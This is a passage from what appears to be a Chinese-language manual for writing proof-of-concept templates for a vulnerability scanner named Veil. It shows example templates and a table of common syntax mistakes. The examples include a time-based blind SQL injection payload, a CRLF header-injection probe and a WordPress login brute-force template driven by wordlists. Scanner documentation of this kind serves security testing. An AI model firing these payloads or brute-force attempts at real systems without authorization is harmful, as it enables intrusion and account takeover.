## name: SQL 时间盲注检测
## author: hack007x
## severity: high
## tags: sqli,blind,time-based

GET /api/user?id=1'%20AND%20SLEEP(10)--%20- HTTP/1.1
Host: {{Hostname}}

#@ timeout: 30
#@ matcher: response_time > 10
#@ matcher: status_code == 200
```

### 示例 9：CRLF 注入检测

```poc
## id: crlf-injection-001
## name: CRLF 注入检测
## author: hack007x
## severity: medium
## tags: crlf,injection

#$ marker = {{random_token}}

GET /redirect?url=http://example.com%0d%0aX-Injected: {{marker}} HTTP/1.1
Host: {{Hostname}}

#@ matcher: header["x-injected"] contains "{{marker}}"
```

### 示例 10：内置字典弱口令爆破（自动加载）

```poc
## id: wp-brute-001
## name: WordPress 后台弱口令
## author: hack007x
## severity: high
## tags: wordpress,brute,auth

# username 和 password 未被 #$ 定义，
# 引擎自动从 wordlists/wp-users.txt 和 wp-passwords.txt 加载

POST /wp-login.php HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

log={{username}}&pwd={{password}}&wp-submit=Log+In

#@ attack: clusterbomb
#@ matcher: status_code == 302
#@ matcher: header["location"] contains "wp-admin"
#> extract: name=valid_user, from=body, kval=log, internal=true
```

### 示例 11：from=variable 变量重命名传递

```poc
## id: token-relay-001
## name: Token 提取后重命名传递示例
## author: hack007x
## severity: info
## tags: chain,demo

POST /api/login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"user":"admin","pass":"admin123"}

#@ matcher: status_code == 200
#> extract: name=raw_token, from=body, json=$.data.token, internal=true
#> extract: name=bearer_header, from=variable, kval=raw_token

---

GET /api/profile HTTP/1.1
Host: {{Hostname}}
Authorization: Bearer {{bearer_header}}

#@ matcher: status_code == 200
#@ matcher: body contains '"email"'
```

---

## 18. 常见错误与正确写法对照表

| 错误写法 | 错误原因 | 正确写法 |
|--------|--------|--------|
| `##name: Test` | `##` 后无空格，静默丢弃 | `## name: Test` |
| `#@matcher: x==1` | `#@` 后无空格，静默丢弃 | `#@ matcher: x == 1` |
| `#>extract: name=x` | `#>` 后无空格，静默丢弃 | `#> extract: name=x, regex=/pattern/` |
| `#$var = hello` | `#$` 后无空格，静默丢弃 | `#$ var = hello` |
| `@ condition: and` | 缺少 `#`，静默丢弃 | `#@ condition: and` |
| 缺少 `## id:` | 必填字段缺失，模板被 SKIP | 必须写 `## id: xxx` |
| 缺少 `## name:` | 必填字段缺失，模板被 SKIP | 必须写 `## name: xxx` |
| 缺少 `## author:` | 必填字段缺失，模板被 SKIP | 必须写 `## author: xxx` |
| 缺少 `## severity:` | 必填字段缺失，模板被 SKIP | 必须写 `## severity: xxx` |
| `## cvss-score: 15` | 超出 0-10 范围 | `## cvss-score: 7.5` |
| `## verification: yes` | 只接受 true/false | `## verification: true` |
| `#@ timeout: 10s` | 值必须是纯整数 | `#@ timeout: 10` |
| `#@ oob: http-callback` | 不在 dns/http 中 | `#@ oob: http` |
| `#@ attack: bruteforce` | 无效枚举值 | `#@ attack: clusterbomb` |
| `#@ matcher: body contains error` | 右值没加引号 | `#@ matcher: body contains "error"` |
| `#@ matcher: status_code contains "200"` | 整数不能用 contains | `#@ matcher: status_code == 200` |
| `#@ matcher: response_time > 10` 但 timeout=10 | 请求会先超时 | 加 `#@ timeout: 30` |
| `#> extract: regex=/pattern/` | 缺少 `name=` | `#> extract: name=x, regex=/pattern/` |
| `get /path HTTP/1.1` | 方法必须大写 | `GET /path HTTP/1.1` |
| `#@ matcher:` 写在请求行之前 | 请求级指令在 Pre 区无效，被忽略且验证器报 ERROR | 写在请求行之后 |
| `body contains '[{"id'` | 单引号和双引号嵌套注意 | `body matches /\[\{"id/` 或用单引号 `body contains '{"id'` |
| `#$ path = @file(dict.txt)` 文件不存在 | 变量为空 | 确保文件路径正确 |
| `#@ follow_redirects: ok` | 无效值，只接受 true/false/1/0/yes/no | `#@ follow_redirects: true` |
| `#@ stop_scan: on` | 无效值，只接受 true/false/1/0/yes/no | `#@ stop_scan: true` |
| `#> extract: name=x, from=variable` 不加 kval | 省略 kval 时默认用 name=x 本身作键查找变量 | 若要读别的变量须加 `kval=源变量名` |
| `#$ a = "" \| "" \| ""` | 管道分割后全为空值，整体退化为空单值变量 | 确保管道分割后至少有一个非空值 |

---

*Veil v1.2.4 · PoC 编写完全手册 · 如有问题请提交 Issue*